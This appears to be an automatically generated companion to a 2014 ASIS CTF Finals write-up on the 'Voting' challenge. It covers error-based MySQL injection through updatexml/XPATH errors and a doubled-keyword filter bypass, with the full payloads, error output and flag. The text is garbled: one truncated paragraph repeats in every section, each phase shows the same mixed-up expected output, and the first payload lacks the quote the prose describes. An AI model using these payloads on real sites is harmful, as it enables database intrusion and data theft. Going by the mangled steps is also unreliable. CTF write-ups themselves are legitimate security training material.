# ASIS Cyber Security Contest Finals 2014: Voting

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F1C3D587B27DD9AB`
> Repository: ctfs/write-ups-2014
> Original path: asis-ctf-finals-2014/voting/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/asis-ctf-finals-2014/voting/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Asis CTF Finals 2014
**Difficulty:** 

## Description

This website shows a poll for operating systems where the user can choose between Windows, Linux and Mac. When submitting your choice, the following data is submitted: That’s not a lot of data, so let’s try some basic SQL injection: os=Linux'&submit=Submit. This gives the following error: That’s very interesting. We can use this error, to give us data by creating a malformed XPATH query: The result: That’s not the result we wanted, but still interesting. It appears some of our keywords were stripped, such as where, select and from. It also removed the or in information. Let’s try a simple trick: This gives us XPATH syntax error: 'tbl_flag,tbl_flag,tbl_poll,tbl_p'. The tbl_flag must contain o

## Concept

This website shows a poll for operating systems where the user can choose between Windows, Linux and Mac. When submitting your choice, the following data is submitted: That’s not a lot of data, so let’s try some basic SQL injection: os=Linux'&submit=Submit. This gives the following error: That’s very interesting. We can use this error, to give us data by creating a malformed XPATH query: The result: That’s not the result we wanted, but still interesting. It appears some of our keywords were stripped, such as where, select and from. It also removed the or in information. Let’s try a simple trick: This gives us XPATH syntax error: 'tbl_flag,tbl_flag,tbl_poll,tbl_p'. The tbl_flag must contain o

## Objective

Reproduce the documented solution for ASIS Cyber Security Contest Finals 2014: Voting and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Phases

### analysis: Write-up

This website shows a poll for operating systems where the user can choose between Windows, Linux and Mac. When submitting your choice, the following data is submitted: That’s not a lot of data, so let’s try some basic SQL injection: os=Linux'&submit=Submit. This gives the following error: That’s very interesting. We can use this error, to give us data by creating a malformed XPATH query: The result: That’s not the result we wanted, but still interesting. It appears some of our keywords were stri

Documented artifact:
os=Linux&submit=Submit

**Expected:** You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''Linux''' at line 1
...
You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '(0,concat('.',( group_concat(table_name) infmation_schema.columns table_schema' at line 1
...
XPATH syntax error: 'ASIS_1dc337d61dac5cb910eb5b8c11'

### analysis: Write-up (command 2)

This website shows a poll for operating systems where the user can choose between Windows, Linux and Mac. When submitting your choice, the following data is submitted: That’s not a lot of data, so let’s try some basic SQL injection: os=Linux'&submit=Submit. This gives the following error: That’s very interesting. We can use this error, to give us data by creating a malformed XPATH query: The result: That’s not the result we wanted, but still interesting. It appears some of our keywords were stri

Documented artifact:
os=Linux'-updatexml(0,concat('.',(SELECT group_concat(table_name) FROM information_schema.columns where table_schema != 'information_schema' LIMIT 10 ),'1'),2)#&submit=Submit

**Expected:** You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''Linux''' at line 1
...
You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '(0,concat('.',( group_concat(table_name) infmation_schema.columns table_schema' at line 1
...
XPATH syntax error: 'ASIS_1dc337d61dac5cb910eb5b8c11'

### analysis: Write-up (command 3)

This website shows a poll for operating systems where the user can choose between Windows, Linux and Mac. When submitting your choice, the following data is submitted: That’s not a lot of data, so let’s try some basic SQL injection: os=Linux'&submit=Submit. This gives the following error: That’s very interesting. We can use this error, to give us data by creating a malformed XPATH query: The result: That’s not the result we wanted, but still interesting. It appears some of our keywords were stri

Documented artifact:
os=Linux'-upUPDATEdatexml(0,concat('.',(SselectELECT group_concat(table_name) FfromROM infoORrmation_schema.columns wwherehere table_schema != 'infoORrmation_schema' LlimitIMIT 10 ),'1'),2)#&submit=Submit

**Expected:** You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''Linux''' at line 1
...
You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '(0,concat('.',( group_concat(table_name) infmation_schema.columns table_schema' at line 1
...
XPATH syntax error: 'ASIS_1dc337d61dac5cb910eb5b8c11'

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `asis-ctf-finals-2014/voting/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/asis-ctf-finals-2014/voting/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
